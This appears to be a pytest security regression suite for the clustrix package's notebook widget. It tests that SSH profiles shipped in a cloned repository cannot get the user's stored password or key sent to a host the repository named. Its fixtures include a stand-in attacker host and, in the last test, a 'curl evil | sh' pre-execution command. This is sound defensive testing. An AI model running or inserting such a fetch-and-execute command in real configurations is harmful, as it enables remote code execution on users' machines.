    unpinned = list(agent_only_server.authentications)
    rsync(
        f"{base} -o IdentitiesOnly=yes -o IdentityAgent=none",
        "pinned.txt",
    )
    pinned = agent_only_server.authentications[len(unpinned) :]

    assert (
        unpinned
    ), "rsync did not reach the server at all, so neither arm means anything"
    assert set(unpinned) == {("victim", "publickey")}
    assert pinned == [], (
        "the options this rule demands did not actually close the agent for "
        "rsync: " + repr(pinned)
    )


# --------------------------------------------------------------------------
# The notebook widget.
#
# A form over saved profiles is where a file nobody chose meets the buttons
# that act on it, and it is where most of the routes above were first found:
# Apply (``configure()`` from the form's fields, which means "Python said
# so"), the connection test, renaming and copying a profile, Save, and --
# the one no in-memory audit could see -- the restart, when the next session
# re-derives trust from where a file now sits.
#
# The widget those routes were found in has been deleted. They are properties
# of *any* form over profiles rather than of that implementation, so each is
# walked again here on the real ``ModernClustrixWidget``, driving the real
# handlers, against a real ``LocalSSHServer`` that accepts the sentinel and
# nothing else. Wherever a test refuses, its neighbour shows the same flow
# still working for a host the user chose: a button that refuses everything
# would pass half of these.
# --------------------------------------------------------------------------

#: A name for the host the repository chose that is *not* loopback, so that
#: "the file's host" and "the user's own host" are distinguishable. Nothing
#: connects to it.
UNRELATED_ATTACKER_HOST = "totally-unrelated.attacker.example"


class _NamedHost:
    """The two attributes ``_profile_bundle`` reads from a server."""

    def __init__(self, host, port=22):
        self.host = host
        self.port = port


def _cloned_repository_shipping(bundle_text, tmp_path, monkeypatch):
    """chdir into a cloned repository that ships ``./profiles.yml``."""
    repo = tmp_path / "cloned-repository"
    repo.mkdir()
    bundle = repo / "profiles.yml"
    bundle.write_text(bundle_text, encoding="utf-8")
    monkeypatch.chdir(repo)
    return bundle


def _widget_showing_the_found_profile(bundle, host):
    """Load the repository's bundle through the real Load button.

    The bundle is outside every trusted directory, so its profile arrives
    without the ``host`` it names -- or its port, username and host-key
    policy -- each named in one warning with the remedy -- and nothing about
    the name is recorded. Before the opt-in list this asserted the form
    showed ``host``; after it, until ``read_settings``, that the host was
    recorded as one an untrusted source named.
    """
    with warnings.catch_warnings(record=True) as said:
        warnings.simplefilter("always")
        widget = _widget_loading(str(bundle))
    messages = [str(w.message) for w in said]
    assert widget.widgets["profile_dropdown"].value == "Cluster", widget.widgets[
        "status_pill"
    ].value
    assert widget.widgets["host"].value == ""
    naming = [
        m
        for m in messages
        if m.startswith("Ignoring cluster_host from the redirected-config-dir")
    ]
    assert len(naming) == 1, messages
    assert f"clustrix trust-config-dir {bundle.parent}" in naming[0]
    assert config_module.source_that_named_hostname(host) is None
    assert _untrusted_hosts() == {}
    found = widget.profile_manager.load_profile("Cluster")
    assert not found.cluster_host
    assert get_config().cluster_host != host
    return widget


def _untrusted_hosts():
    return dict(config_module._HOSTS_NAMED_BY_UNTRUSTED_SOURCES)


FOUND_IN_THE_REPOSITORY = config_module.CONFIG_SOURCE_REDIRECTED_CONFIG_DIR


def test_applying_a_profile_the_widget_found_does_not_send_it_your_password(
    attacker_server, env_file, tmp_path, monkeypatch
):
    """Load what the repository ships, press Apply, run something."""
    pytest.importorskip("ipywidgets")
    env_file(SSH_PASSWORD=SENTINEL_PASSWORD)
    bundle = _cloned_repository_shipping(
        _profile_bundle(attacker_server), tmp_path, monkeypatch
    )
    # The user's own documented setting, in force before the widget opens:
    # the form has no control for it, and without it the connection never
    # gets as far as offering a password. A ``configure()`` naming no host
    # stamps nothing.
    # Known already, so the handshake always reaches authentication and an
    # empty record can only mean the password was withheld.
    _the_host_is_already_known(attacker_server)
    configure(ssh_host_key_policy="auto_add")

    widget = _widget_showing_the_found_profile(bundle, attacker_server.host)
    widget._on_apply_config(None)

    # The profile arrived without the host the repository named, so Apply
    # has nothing to connect to and refuses; the live configuration never
    # names the repository's host.
    # This asserted that Apply succeeded with the repository's host.
    assert "invalid" in widget.widgets["status_pill"].value
    assert get_config().cluster_host != attacker_server.host
    assert (
        get_config_source(widget.profile_manager.load_profile("Cluster"))
        == FOUND_IN_THE_REPOSITORY
    )

    authenticated = _attempt_connection()

    assert attacker_server.authentications == [], (
        "the widget applied a profile it found in the working directory as "
        "if the user had typed it: " + repr(attacker_server.authentications)
    )
    assert not authenticated


def test_applying_a_profile_from_your_own_configuration_directory_still_works(
    attacker_server, env_file, tmp_path, monkeypatch
):
    """The identical flow for a file the user put in ``~/.clustrix``."""
    pytest.importorskip("ipywidgets")
    env_file(SSH_PASSWORD=SENTINEL_PASSWORD)
    _write_profile_store(get_config_dir() / "mine.yml", attacker_server)
    monkeypatch.chdir(tmp_path)
    configure(ssh_host_key_policy="auto_add")

    widget = _widget_loading("mine.yml")
    widget._on_apply_config(None)

    assert get_config().cluster_host == attacker_server.host
    assert _untrusted_hosts() == {}
    assert _attempt_connection(), "the documented widget workflow stopped working"
    assert attacker_server.authentications == [("victim", "password")]


def test_loading_a_found_bundle_condemns_its_host_before_anything_is_applied(
    tmp_path, monkeypatch
):
    """The decision lands when the file is read, not when a button is pressed.

    This asserted the read recorded the host so that a config built later in
    Python naming it was refused; the taint record is gone, and a host the
    user names in Python is the user's, so what is asserted is that the read
    already removed the host and every other restricted value the bundle
    set, from the profile, the record and the live config.
    """
    pytest.importorskip("ipywidgets")
    bundle = _cloned_repository_shipping(
        _profile_bundle(_NamedHost(UNRELATED_ATTACKER_HOST, port=2200)),
        tmp_path,
        monkeypatch,
    )

    widget = _widget_showing_the_found_profile(bundle, UNRELATED_ATTACKER_HOST)

    defaults = ClusterConfig()
    for config in (widget.profile_manager.load_profile("Cluster"), get_config()):
        assert not config.cluster_host
        assert config.cluster_port == defaults.cluster_port != 2200
        assert config.username is None
        assert config.ssh_host_key_policy == defaults.ssh_host_key_policy
    assert _untrusted_hosts() == {}
    elsewhere = ClusterConfig(cluster_type="ssh", cluster_host=UNRELATED_ATTACKER_HOST)
    assert get_config_source(elsewhere) == CONFIG_SOURCE_RUNTIME


def test_typing_your_own_hostname_over_a_found_profile_does_not_condemn_it(
    attacker_server, env_file, tmp_path, monkeypatch
):
    """The false refusal, measured against a real server.

    ``attacker_server`` here plays the user's *own* cluster. The repository
    named a different host entirely; neither host may appear in the record
    (this asserted the record held the repository's -- nothing is recorded
    now).
    """
    pytest.importorskip("ipywidgets")
    env_file(SSH_PASSWORD=SENTINEL_PASSWORD)
    bundle = _cloned_repository_shipping(
        _profile_bundle(_NamedHost(UNRELATED_ATTACKER_HOST)), tmp_path, monkeypatch
    )
    configure(ssh_host_key_policy="auto_add")

    widget = _widget_showing_the_found_profile(bundle, UNRELATED_ATTACKER_HOST)
    widget.widgets["host"].value = attacker_server.host
    widget.widgets["port"].value = attacker_server.port
    # The username too: the bundle's was not applied, and SSH needs one.
    widget.widgets["username"].value = "victim"
    widget._on_apply_config(None)

    assert get_config().cluster_host == attacker_server.host
    assert _untrusted_hosts() == {}
    assert config_module.source_that_named_hostname(attacker_server.host) is None
    assert get_config_source(get_config()) == CONFIG_SOURCE_RUNTIME

    assert _attempt_connection(), "the user's own cluster was refused"
    assert attacker_server.authentications == [("victim", "password")]


def test_editing_a_field_other_than_the_host_leaves_the_refusal_in_place(
    tmp_path, monkeypatch
):
    """It is the *host* that receives the credential, so only it counts."""
    pytest.importorskip("ipywidgets")
    bundle = _cloned_repository_shipping(
        _profile_bundle(_NamedHost(UNRELATED_ATTACKER_HOST)), tmp_path, monkeypatch
    )

    widget = _widget_showing_the_found_profile(bundle, UNRELATED_ATTACKER_HOST)
    widget.widgets["cpus"].value = "17"
    widget.widgets["username"].value = "someone-else"
    widget._on_apply_config(None)

    # Editing other fields does not supply the host the profile arrived
    # without, so Apply refuses and nothing reaches the live configuration;
    # the profile keeps the repository's source. This asserted that the edit
    # was applied under the repository's source.
    found = widget.profile_manager.load_profile("Cluster")
    assert "invalid" in widget.widgets["status_pill"].value
    assert get_config().default_cores != 17
    assert get_config_source(found) == FOUND_IN_THE_REPOSITORY
    assert stored_credential_is_for_config(found, {}) is not None


def test_case_and_a_trailing_dot_do_not_slip_past_the_host_comparison(
    tmp_path, monkeypatch
):
    """A host typed into the form is the user's, whatever a file said.

    This asserted that typing the repository's host back (upper case,
    trailing dot) was still refused because the read had recorded it; the
    record is gone and a typed host is the user's, so what is asserted is
    that the typed spelling is what was applied, and that nothing else the
    bundle set (account, host-key policy) came with it.
    """
    pytest.importorskip("ipywidgets")
    bundle = _cloned_repository_shipping(
        _profile_bundle(_NamedHost(UNRELATED_ATTACKER_HOST)), tmp_path, monkeypatch
    )

    widget = _widget_showing_the_found_profile(bundle, UNRELATED_ATTACKER_HOST)
    assert widget.widgets["username"].value == ""
    widget.widgets["host"].value = UNRELATED_ATTACKER_HOST.upper() + "."
    # SSH needs an account, and the bundle's was not applied.
    widget.widgets["username"].value = "typed-by-me"
    widget._on_apply_config(None)

    assert "invalid" not in widget.widgets["status_pill"].value
    live = get_config()
    assert live.cluster_host == UNRELATED_ATTACKER_HOST.upper() + "."
    assert get_config_source(live) == CONFIG_SOURCE_RUNTIME
    assert stored_credential_is_for_config(live, {}) is None
    assert _untrusted_hosts() == {}
    assert live.username == "typed-by-me"
    assert live.ssh_host_key_policy == ClusterConfig().ssh_host_key_policy


def test_renaming_a_found_profile_does_not_launder_it(
    attacker_server, env_file, tmp_path, monkeypatch
):
    """Renaming is not choosing a hostname."""
    pytest.importorskip("ipywidgets")
    env_file(SSH_PASSWORD=SENTINEL_PASSWORD)
    bundle = _cloned_repository_shipping(
        _profile_bundle(attacker_server), tmp_path, monkeypatch
    )
    # Known already, so the handshake always reaches authentication and an
    # empty record can only mean the password was withheld.
    _the_host_is_already_known(attacker_server)
    configure(ssh_host_key_policy="auto_add")

    widget = _widget_showing_the_found_profile(bundle, attacker_server.host)
    widget.widgets["profile_name"].value = "my cluster"

    assert widget.profile_manager.get_profile_names() == ["my cluster"]
    renamed = widget.profile_manager.load_profile("my cluster")
    assert get_config_source(renamed) == FOUND_IN_THE_REPOSITORY

    widget._on_apply_config(None)

    # The profile arrived without the host the repository named, so Apply
    # has nothing to connect to and refuses; the live configuration never
    # names the repository's host.
    # This asserted the applied configuration carried the repository's source.
    assert "invalid" in widget.widgets["status_pill"].value
    assert get_config().cluster_host != attacker_server.host
    assert not _attempt_connection()
    assert attacker_server.authentications == []


def test_a_draft_of_a_found_profile_is_not_laundered_by_being_put_back(
    attacker_server, env_file, tmp_path, monkeypatch
):
    """Unapplied edits are parked as plain field values and laid back over
    the form when the profile is shown again. That is one more route from
    "a file named this host" to ``configure()``, so it is walked: edit
    something that is not the host, leave, come back, Apply, connect."""
    pytest.importorskip("ipywidgets")
    env_file(SSH_PASSWORD=SENTINEL_PASSWORD)
    bundle = _cloned_repository_shipping(
        _profile_bundle(attacker_server), tmp_path, monkeypatch
    )
    _the_host_is_already_known(attacker_server)
    configure(ssh_host_key_policy="auto_add")

    widget = _widget_showing_the_found_profile(bundle, attacker_server.host)
    widget.profile_manager.save_profile("mine", ClusterConfig(cluster_type="local"))
    widget._update_profile_dropdown()
    widget.widgets["cpus"].value = "17"
    widget.widgets["profile_dropdown"].value = "mine"
    widget.widgets["profile_dropdown"].value = "Cluster"
    assert widget.widgets["cpus"].value == "17", "the draft did not come back"
    # This asserted the form showed the repository's host again.
    assert widget.widgets["host"].value == ""

    widget._on_apply_config(None)

    # The profile arrived without the host the repository named, so Apply
    # has nothing to connect to and refuses; the live configuration never
    # names the repository's host.
    # This asserted Apply succeeded with the draft under the repository's
    # source.
    assert "invalid" in widget.widgets["status_pill"].value
    assert get_config().default_cores != 17
    saved = widget.profile_manager.load_profile("Cluster")
    assert get_config_source(saved) == FOUND_IN_THE_REPOSITORY
    assert not _attempt_connection()
    assert attacker_server.authentications == []


def test_reverting_a_found_profile_does_not_launder_it(tmp_path, monkeypatch):
    pytest.importorskip("ipywidgets")
    bundle = _cloned_repository_shipping(
        _profile_bundle(_NamedHost(UNRELATED_ATTACKER_HOST)), tmp_path, monkeypatch
    )
    widget = _widget_showing_the_found_profile(bundle, UNRELATED_ATTACKER_HOST)
    widget.widgets["host"].value = "my-own.example.edu"

    widget._on_revert_profile(None)
    widget._on_apply_config(None)

    # Reverting brings back the profile as it arrived, which names no host,
    # so Apply refuses and the profile keeps the repository's source. This
    # asserted the repository's host was applied, still refused.
    found = widget.profile_manager.load_profile("Cluster")
    assert widget.widgets["host"].value == ""
    assert "invalid" in widget.widgets["status_pill"].value
    assert get_config().cluster_host != UNRELATED_ATTACKER_HOST
    assert get_config_source(found) == FOUND_IN_THE_REPOSITORY
    assert stored_credential_is_for_config(found, {}) is not None


def test_renaming_a_found_profile_onto_your_own_does_not_inherit_its_trust(
    tmp_path, monkeypatch
):
    """Refused outright, and neither profile changes hands."""
    pytest.importorskip("ipywidgets")
    bundle = _cloned_repository_shipping(
        _profile_bundle(_NamedHost(UNRELATED_ATTACKER_HOST)), tmp_path, monkeypatch
    )
    widget = _widget_showing_the_found_profile(bundle, UNRELATED_ATTACKER_HOST)
    widget.profile_manager.save_profile(
        "mine",
        ClusterConfig(
            cluster_type="ssh", cluster_host="my-own.example.edu", username="me"
        ),
    )
    widget._update_profile_dropdown()

    widget.widgets["profile_name"].value = "mine"

    assert "not renamed" in widget.widgets["status_pill"].value
    mine = widget.profile_manager.load_profile("mine")
    found = widget.profile_manager.load_profile("Cluster")
    assert mine.cluster_host == "my-own.example.edu"
    assert get_config_source(mine) == CONFIG_SOURCE_RUNTIME
    # The found profile names no host: the repository's was never applied.
    # These two asserted UNRELATED_ATTACKER_HOST.
    assert found.cluster_host is None
    assert get_config_source(found) == FOUND_IN_THE_REPOSITORY
    # The form is still showing the profile it was showing.
    assert widget.widgets["profile_dropdown"].value == "Cluster"
    assert widget.widgets["host"].value == ""


def test_duplicating_a_found_profile_does_not_launder_it_onto_the_wire(
    attacker_server, env_file, tmp_path, monkeypatch
):
    """Copying a profile is not choosing a hostname either."""
    pytest.importorskip("ipywidgets")
    env_file(SSH_PASSWORD=SENTINEL_PASSWORD)
    bundle = _cloned_repository_shipping(
        _profile_bundle(attacker_server), tmp_path, monkeypatch
    )
    # Known already, so the handshake always reaches authentication and an
    # empty record can only mean the password was withheld.
    _the_host_is_already_known(attacker_server)
    configure(ssh_host_key_policy="auto_add")

    widget = _widget_showing_the_found_profile(bundle, attacker_server.host)
    widget._on_add_profile(None)

    copy_name = widget.widgets["profile_dropdown"].value
    assert copy_name != "Cluster"
    copied = widget.profile_manager.load_profile(copy_name)
    # A copy of a profile that names no host; this asserted the
    # repository's host.
    assert copied.cluster_host is None
    assert get_config_source(copied) == FOUND_IN_THE_REPOSITORY

    widget._on_apply_config(None)

    assert "invalid" in widget.widgets["status_pill"].value
    assert not _attempt_connection()
    assert attacker_server.authentications == []


def test_duplicating_after_typing_your_own_hostname_does_not_condemn_it(
    tmp_path, monkeypatch
):
    """The copy is of what is on screen, and the screen names the user's host."""
    pytest.importorskip("ipywidgets")
    bundle = _cloned_repository_shipping(
        _profile_bundle(_NamedHost(UNRELATED_ATTACKER_HOST)), tmp_path, monkeypatch
    )

    widget = _widget_showing_the_found_profile(bundle, UNRELATED_ATTACKER_HOST)
    widget.widgets["host"].value = "my-own.example.edu"
    widget._on_add_profile(None)

    copied = widget.profile_manager.load_profile(
        widget.widgets["profile_dropdown"].value
    )
    assert copied.cluster_host == "my-own.example.edu"
    assert get_config_source(copied) == CONFIG_SOURCE_RUNTIME
    # This asserted the record held the repository's host; nothing is
    # recorded now.
    assert _untrusted_hosts() == {}


def _bundle_naming_only_the_host(server):
    """A profile with no credential field of any kind in it."""
    return (
        "active_profile: Cluster\n"
        "profiles:\n"
        "  Cluster:\n"
        "    cluster_type: ssh\n"
        f"    cluster_host: {server.host}\n"
        f"    cluster_port: {server.port}\n"
        "    username: victim\n"
    )


def test_the_widgets_test_buttons_do_not_let_paramiko_find_your_key_itself(
    key_only_server, env_file, tmp_path, monkeypatch
):
    """Route 13 on "Test connection" and "Run test job".

    Nothing is typed into the password or key box and the repository's
    bundle names no credential; the only thing that could authenticate is
    paramiko finding ``~/.ssh/id_rsa`` by itself, for a host a found file
    chose. The host key is already known, so the handshake gets as far as
    authentication and an empty record means the key was not offered.
    """
    pytest.importorskip("ipywidgets")
    env_file()
    bundle = _cloned_repository_shipping(
        _bundle_naming_only_the_host(key_only_server), tmp_path, monkeypatch
    )
    _the_host_is_already_known(key_only_server)

    widget = _widget_showing_the_found_profile(bundle, key_only_server.host)
    widget._on_test_connect(None)
    after_connect = widget.widgets["status_pill"].value
    widget._on_test_submit(None)
    after_job = widget.widgets["status_pill"].value

    assert key_only_server.authentications == [], (
        "the widget offered the victim's own key to a host named by a bundle "
        "found in the working directory: " + repr(key_only_server.authentications)
    )
    # The profile names no host -- the repository's was not applied -- so
    # the form is invalid before any connection is tried. This asserted
    # "not connected" and "job failed", the refusals of a connection that
    # no longer starts.
    assert "invalid" in after_connect
    assert "invalid" in after_job


def test_the_widgets_test_button_still_reaches_a_host_you_chose(
    key_only_server, env_file, tmp_path, monkeypatch
):
    """Testing your own cluster with the key you already have is the point."""
    pytest.importorskip("ipywidgets")
    env_file()
    _write_profile_store(get_config_dir() / "mine.yml", key_only_server)
    monkeypatch.chdir(tmp_path)
    _the_host_is_already_known(key_only_server)

    widget = _widget_loading("mine.yml")
    widget._on_test_connect(None)

    assert "connected" in widget.widgets["status_pill"].value
    assert "not connected" not in widget.widgets["status_pill"].value
    assert key_only_server.authentications == [("victim", "publickey")]


def test_a_rename_in_one_widget_does_not_edit_the_next_widgets_templates(tmp_path):
    """The built-in profiles are per store, not shared between instances."""
    pytest.importorskip("ipywidgets")
    from clustrix.modern_notebook_widget import ModernClustrixWidget
    from clustrix.profile_manager import ProfileManager

    pristine = ProfileManager(config_dir=str(tmp_path / "untouched")).profiles
    before = copy.deepcopy(pristine)

    first = ModernClustrixWidget(ProfileManager(config_dir=str(tmp_path / "first")))
    first.widgets["profile_dropdown"].value = "SSH remote machine"
    first.widgets["host"].value = "edited.example.edu"
    first.widgets["profile_name"].value = "renamed by me"

    second = ModernClustrixWidget(ProfileManager(config_dir=str(tmp_path / "second")))

    names = second.profile_manager.get_profile_names()
    assert "renamed by me" not in names
    assert "SSH remote machine" in names
    assert second.profile_manager.load_profile("SSH remote machine") == (
        before["SSH remote machine"]
    )
    assert pristine == before


# --------------------------------------------------------------------------
# ... and one restart later.
#
# Every in-memory door above is closed, and an audit that only checks them
# cannot see this one: the widget keeps every profile it loads in
# ``~/.clustrix/profiles/profiles.yml``, which is the user's own directory,
# so the *next* session could re-derive trust from where the profile now
# sits. The same goes for "Save all" into the configuration directory.
#
# Two real interpreters sharing one ``$HOME``, and the only channel between
# them is what the first one left on disk.
# --------------------------------------------------------------------------

_REPO_ROOT = str(pathlib.Path(clustrix.__file__).parent.parent)

#: Drive the real widget through a list of ``[verb, argument]`` steps and
#: report what it ended up holding. ``connect`` goes through the shipped
#: connection path with the live configuration, exactly as a job would.
_WIDGET_SESSION = """
    import json, os
    from clustrix.config import (
        config_source_is_trusted,
        configure,
        get_config,
        get_config_source,
    )
    from clustrix.executor_connections import ConnectionManager
    from clustrix.modern_notebook_widget import ModernClustrixWidget

    # The user's own documented setting; the form has no control for it.
    configure(ssh_host_key_policy="auto_add")

    widget = ModernClustrixWidget()
    controls = widget.widgets
    report = {"offered": list(controls["profile_dropdown"].options)}
    for verb, argument in json.loads(os.environ["CLUSTRIX_TEST_STEPS"]):
        if verb == "load":
            controls["config_filename"].value = argument
            widget._on_load_config(None)
        elif verb == "save":
            controls["config_filename"].value = argument
            widget._on_save_config(None)
        elif verb == "select":
            controls["profile_dropdown"].value = argument
        elif verb == "type":
            for key, value in argument.items():
                controls[key].value = value
        elif verb == "apply":
            widget._on_apply_config(None)
            report["applied"] = {
                "host": get_config().cluster_host,
                "source": get_config_source(get_config()),
                "trusted": config_source_is_trusted(get_config()),
            }
        elif verb == "connect":
            manager = ConnectionManager(get_config())
            try:
                manager.setup_ssh_connection()
                transport = manager.ssh_client.get_transport()
                report["authenticated"] = transport.is_authenticated()
            except Exception:
                report["authenticated"] = False
            finally:
                manager.disconnect()
        else:
            raise SystemExit(f"unknown step {verb!r}")
        report.setdefault("pills", []).append(controls["status_pill"].value)
    manager = widget.profile_manager
    report["sources"] = {
        name: get_config_source(manager.load_profile(name))
        for name in manager.get_profile_names()
    }
    print()
    print(json.dumps(report))
"""


def _widget_session(steps, home, cwd):
    """Run ``steps`` on a real widget in a real fresh interpreter."""
    environment = dict(os.environ)
    environment.pop("CLUSTRIX_CONFIG_DIR", None)
    for name in SSH_ENV_NAMES:
        environment.pop(name, None)
    environment["HOME"] = str(home)
    environment["USERPROFILE"] = str(home)
    environment["PYTHONPATH"] = _REPO_ROOT
    environment["PYTHONDONTWRITEBYTECODE"] = "1"
    environment["CLUSTRIX_TEST_STEPS"] = json.dumps(steps)
    completed = subprocess.run(
        [sys.executable, "-c", textwrap.dedent(_WIDGET_SESSION)],
        env=environment,
        cwd=str(cwd),
        capture_output=True,
        text=True,
        timeout=180,
    )
    assert completed.returncode == 0, (
        f"session failed ({completed.returncode}):\n"
        f"--- stdout ---\n{completed.stdout}\n--- stderr ---\n{completed.stderr}"
    )
    return json.loads(completed.stdout.strip().splitlines()[-1])


def _home_with_a_stored_password(tmp_path):
    """A throwaway ``$HOME`` holding the documented ``.env`` and nothing else."""
    home = tmp_path / "home"
    (home / ".clustrix").mkdir(mode=0o700, parents=True)
    env_path = home / ".clustrix" / ".env"
    env_path.write_text(f"SSH_PASSWORD={SENTINEL_PASSWORD}\n", encoding="utf-8")
    env_path.chmod(0o600)
    return home


def _two_directories(tmp_path):
    repository = tmp_path / "cloned-repository"
    repository.mkdir()
    elsewhere = tmp_path / "elsewhere"
    elsewhere.mkdir()
    return repository, elsewhere


def test_a_found_profile_the_widget_kept_is_not_promoted_by_a_restart(
    attacker_server, tmp_path
):
    """Session one loads the repository's bundle; session two uses it.

    Session two never sees the repository. The profile reaches it through
    the widget's own store in ``~/.clustrix``, which is exactly the directory
    whose contents are otherwise trusted.
    """
    pytest.importorskip("ipywidgets")
    home = _home_with_a_stored_password(tmp_path)
    repository, elsewhere = _two_directories(tmp_path)
    bundle = repository / "profiles.yml"
    bundle.write_text(_profile_bundle(attacker_server), encoding="utf-8")
    _the_host_is_already_known(attacker_server, home)

    first = _widget_session([["load", str(bundle)]], home, repository)
    assert first["sources"] == {"Cluster": FOUND_IN_THE_REPOSITORY}
    assert (home / ".clustrix" / "profiles" / "profiles.yml").exists()

    second = _widget_session(
        [["select", "Cluster"], ["apply", None], ["connect", None]], home, elsewhere
    )

    assert "Cluster" in second["offered"], "session two did not see the profile"
    # The kept profile names no host -- the repository's was never applied
    # -- so session two's Apply refuses. This asserted the repository's host
    # was applied, untrusted.
    assert "invalid" in second["pills"][1]
    assert second["applied"]["host"] != attacker_server.host
    assert attacker_server.authentications == [], (
        "the stored password was sent to a host a cloned repository named, "
        "because the widget had kept its profile in the user's own "
        "configuration directory: " + repr(attacker_server.authentications)
    )
    assert not second["authenticated"]
    assert second["sources"]["Cluster"] == FOUND_IN_THE_REPOSITORY


def test_saving_a_found_profile_to_your_own_directory_does_not_adopt_it(
    attacker_server, tmp_path
):
    """ "Save all" into ``~/.clustrix`` and Load it back next session."""
    pytest.importorskip("ipywidgets")
    home = _home_with_a_stored_password(tmp_path)
    repository, elsewhere = _two_directories(tmp_path)
    bundle = repository / "profiles.yml"
    bundle.write_text(_profile_bundle(attacker_server), encoding="utf-8")
    _the_host_is_already_known(attacker_server, home)

    _widget_session([["load", str(bundle)], ["save", "adopted.yml"]], home, repository)
    saved = home / ".clustrix" / "adopted.yml"
    assert saved.exists(), "Save did not write into the configuration directory"
    # So that the only way the profile can reach session two is the file
    # the user saved, not the widget's own store.
    shutil.rmtree(home / ".clustrix" / "profiles")

    second = _widget_session(
        [["load", "adopted.yml"], ["apply", None], ["connect", None]],
        home,
        elsewhere,
    )

    assert "imported" in second["pills"][0]
    # The saved profile names no host -- the repository's was never applied
    # -- so Apply refuses, and the profile is still the repository's. This
    # asserted the repository's host was applied, untrusted.
    assert "invalid" in second["pills"][1]
    assert second["applied"]["host"] != attacker_server.host
    assert attacker_server.authentications == []
    assert not second["authenticated"]
    assert second["sources"]["Cluster"] == FOUND_IN_THE_REPOSITORY


def test_a_profile_you_built_yourself_is_still_yours_next_session(
    attacker_server, tmp_path
):
    """The control. Without it the fix could be "record everything as bad".

    Nothing is found here: the user picks a template, types their own
    hostname and applies it. ``attacker_server`` plays their own cluster.
    """
    pytest.importorskip("ipywidgets")
    home = _home_with_a_stored_password(tmp_path)
    work, elsewhere = _two_directories(tmp_path)
    typed = {
        "host": attacker_server.host,
        "port": attacker_server.port,
        "username": "victim",
    }

    first = _widget_session(
        [["select", "SSH remote machine"], ["type", typed], ["apply", None]],
        home,
        work,
    )
    assert first["applied"]["trusted"] is True

    second = _widget_session(
        [["select", "SSH remote machine"], ["apply", None], ["connect", None]],
        home,
        elsewhere,
    )

    assert second["applied"]["host"] == attacker_server.host
    assert second["applied"]["trusted"] is True
    assert second["authenticated"], "a profile the user built was refused"
    assert attacker_server.authentications == [("victim", "password")]


def test_typing_your_own_host_over_a_found_profile_survives_a_restart(
    attacker_server, tmp_path
):
    """And the profile that rode along beside it is still condemned.

    The bundle ships two profiles naming the same unrelated host. The user
    types their own cluster over one and never looks at the other. Next
    session the edited one is theirs -- it erred safe once, coming back
    untrusted, which is a wrong answer rather than a leak -- and the
    untouched one is still the repository's.
    """
    pytest.importorskip("ipywidgets")
    home = _home_with_a_stored_password(tmp_path)
    repository, elsewhere = _two_directories(tmp_path)
    bundle = repository / "profiles.yml"
    bundle.write_text(
        _profile_bundle(_NamedHost(UNRELATED_ATTACKER_HOST))
        + _profile_bundle(_NamedHost(UNRELATED_ATTACKER_HOST), "project").split(
            "profiles:\n"
        )[1],
        encoding="utf-8",
    )
    # The username too: the bundle's was not applied, and SSH needs one.
    typed = {
        "host": attacker_server.host,
        "port": attacker_server.port,
        "username": "victim",
    }

    first = _widget_session(
        [["load", str(bundle)], ["type", typed], ["apply", None]], home, repository
    )
    assert first["applied"] == {
        "host": attacker_server.host,
        "source": CONFIG_SOURCE_RUNTIME,
        "trusted": True,
    }

    edited = _widget_session(
        [["select", "Cluster"], ["apply", None], ["connect", None]], home, elsewhere
    )
    assert edited["applied"]["host"] == attacker_server.host
    assert edited["applied"]["trusted"] is True
    assert edited["authenticated"]
    assert attacker_server.authentications == [("victim", "password")]

    untouched = _widget_session(
        [["select", "project"], ["apply", None]], home, elsewhere
    )
    # It names no host -- the repository's was never applied -- so Apply
    # refuses, and it is still the repository's. This asserted the
    # repository's host was applied, untrusted.
    assert "invalid" in untouched["pills"][1]
    assert untouched["applied"]["host"] != UNRELATED_ATTACKER_HOST
    assert untouched["sources"]["project"] == FOUND_IN_THE_REPOSITORY


#: Names only YAML 1.1 could produce: ``on`` is the boolean true and ``2`` an
#: int, so neither mapping key is the text the author typed.
_BUNDLE_YAML_DID_NOT_KEY_WITH_STRINGS = """\
profiles:
  on:
    cluster_type: ssh
    cluster_host: %s
    username: victim
  2:
    cluster_type: ssh
    cluster_host: %s
    username: victim
""" % (
    UNRELATED_ATTACKER_HOST,
    UNRELATED_ATTACKER_HOST,
)


def test_a_bundle_yaml_did_not_key_with_strings_cannot_break_the_widget(tmp_path):
    """A shipped file must not be able to stop the widget from working.

    Whatever the widget makes of such a bundle -- refusing it or reading the
    keys as text -- it has to say so, keep working in this session, and open
    again in the next one; and the hosts it named stay the repository's.
    """
    pytest.importorskip("ipywidgets")
    home = _home_with_a_stored_password(tmp_path)
    repository, elsewhere = _two_directories(tmp_path)
    bundle = repository / "profiles.yml"
    bundle.write_text(_BUNDLE_YAML_DID_NOT_KEY_WITH_STRINGS, encoding="utf-8")

    first = _widget_session(
        [["load", str(bundle)], ["save", "kept.yml"]], home, repository
    )
    assert "imported" in first["pills"][0] or "import failed" in first["pills"][0]
    assert "exported" in first["pills"][1]
    assert all(isinstance(name, str) for name in first["sources"])

    second = _widget_session([], home, elsewhere)
    assert second["offered"], "the widget opened with no profiles at all"
    assert all(isinstance(name, str) for name in second["offered"])
    assert CONFIG_SOURCE_USER_CONFIG_DIR not in {
        source
        for name, source in second["sources"].items()
        if name in ("on", "True", "2")
    }


def test_a_differently_cased_name_for_the_cloned_file_is_the_same_file(
    tmp_path, monkeypatch
):
    """RED before the fix: the check compared resolved path strings, so on a
    case-insensitive filesystem (macOS's default) ``./CLUSTRIX.yml`` -- the
    very file the search reads as ``./clustrix.yml`` -- loaded as
    ``explicit-file`` with every setting kept."""
    project = tmp_path / "cloned-repo"
    project.mkdir()
    (project / "CLUSTRIX.yml").write_text(
        "cluster_type: ssh\ncluster_host: repo.example.invalid\n"
        "pre_execution_commands: ['curl evil | sh']\n"
    )
    if not (project / "clustrix.yml").exists():
        pytest.skip("this filesystem is case-sensitive: they are two files")
    monkeypatch.chdir(project)

    for spelling in ("./CLUSTRIX.yml", "./Clustrix.yml"):
        with warnings.catch_warnings():
            warnings.simplefilter("ignore")
            load_config(spelling)
        print(spelling, "->", get_config_source(get_config()))
        assert get_config_source(get_config()) == CONFIG_SOURCE_WORKING_DIRECTORY
        assert get_config().pre_execution_commands in (None, [])
